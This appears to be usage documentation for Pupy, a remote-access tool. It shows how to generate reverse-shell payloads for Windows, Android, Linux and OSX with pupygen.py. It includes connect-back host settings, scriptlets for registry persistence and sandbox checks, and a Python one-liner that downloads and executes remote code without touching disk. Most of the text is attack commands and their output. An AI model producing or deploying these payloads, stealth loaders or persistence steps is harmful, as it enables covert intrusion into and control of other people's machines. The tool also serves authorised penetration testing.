The "client" thereafter refers to pupy's payload (pp.py) running on the target, independently of who initiate the connection (bind or reverse shell).

##the launchers
Pupy launchers is an abstraction layer to change the behavior of pupy clients before the connection starts.
You can list available launchers with the command :
```bash
$ python pp.py -h
usage: pp.py [-h] {simple,auto_proxy} ...
```
There is currently two launchers. Each launcher's arguments can be displayed with the command : 
```bash
python pp.py <launcher> -h
```
```bash
$ python pp.py simple -h
usage: simple [-h] --host <host:port>
              [--transport {obfs3,tcp_ssl_proxy,tcp_cleartext,tcp_ssl,tcp_base64,scramblesuit,tcp_cleartext_proxy}]
              ...
```
The `simple` launcher doesn't do anything special before connecting to the server using the configured transport.
The `auto_proxy` launcher will try to connect directly to the server. But if it fails, it will try to find the proxy configuration by various methods depending on the OS and attempt to connect using each potential proxy found. 

## the transports
The transport define what protocol pupy will use to exfiltrate. Transports are usually customizable through the launcher options. The default transport used if none is supplied is tcp_ssl.   
Note that Pupy is compatible with obfsproxy's awesome transports like [obfs3](https://gitweb.torproject.org/pluggable-transports/obfsproxy.git/tree/doc/obfs3/obfs3-protocol-spec.txt) or [scramblesuit](http://www.cs.kau.se/philwint/scramblesuit/).

##generate binaries
pp.py can be run on windows, linux and osx directly if the dependencies are in the python path. However some functionalities won't work like the process migration that needs the compiled binaries to work on windows.
###on windows
To generate binaries on windows you can use the precompiled binaries templates :
```bash
$ ./pupygen.py -h
usage: pupygen.py [-h]
                  [-f {apk,exe_x86,exe_x64,dll_x86,dll_x64,py,py_oneliner}]
                  [-o OUTPUT] [-s SCRIPTLET] [-l] [--randomize-hash]
                  [--debug-scriptlets]
                  {simple,auto_proxy} ...

$ ./pupygen.py simple -h
usage: simple [-h] --host <host:port>
                  [--transport {obfs3,tcp_cleartext,tcp_ssl,tcp_base64,scramblesuit}]
                  ...
$ ./pupygen.py simple --host 192.168.2.131:443
binary generated with config :
OUTPUT_PATH = /opt/pupy/pupy/pupyx86.exe
LAUNCHER = 'simple'
LAUNCHER_ARGS = ['--host', '192.168.2.131:443']
SCRIPTLETS = []
```
pupygen.py can embed an offline script with the exe/dll you generate. This script will be executed before connecting back and can be used to add some offline capabilities like adding persistence through registry, checking for sandboxed environment, ... etc

##on Android
```bash
$ ./pupygen.py -f apk simple --host 192.168.2.131:443
[+] packaging the apk ... (can take a 10-20 seconds)
...
jar signed.

binary generated with config :
OUTPUT_PATH = /opt/pupy/pupy.apk
LAUNCHER = 'simple'
LAUNCHER_ARGS = ['--host', '192.168.2.131:443']
SCRIPTLETS = []
```

###on linux & OSX
There is multiple options.  
The first one is to use the already installed python installation on your target and package a pure python payload :
```
$ ./pupygen.py -f py simple --transport tcp_ssl --host 192.168.1.1
[+] generating payload ...
embedding /usr/local/lib/python2.7/dist-packages/rpyc ...
embedding /opt/pupy/pupy/network ...
[+] payload successfully generated with config :
OUTPUT_PATH = /opt/pupy/pupy/pupy_packed.py
LAUNCHER = 'simple'
LAUNCHER_ARGS = ['--transport', 'tcp_ssl', '--host', '192.168.1.1']
SCRIPTLETS = []
```
Once the script executed on the linux/OSX host, you should have a pupy session. All non-standard dependencies are packaged inside the payload and loaded from memory.  
The same thing can be loaded remotely from a single line by using the py_oneliner format. This method has the advantage of not leaving any trace on the disk and can be deployed easily from a ssh shell using ssh tunnels
```
$ ./pupygen.py -f py_oneliner simple --transport tcp_ssl --host 192.168.1.1
```
then execute follow the instructions. Your python one-liner should looks like : 
```
python -c 'import urllib;exec urllib.urlopen("http://X.X.X.X:8080/index").read()'
```

The second option is to package a linux/OSX payload is to use pyinstaller to create a standalone binary. This method has the advantage to work even if there is no recent/compatible python version installed on the host. You may need the following hidden imports in your .spec file :
- uuid
- pty
- tty

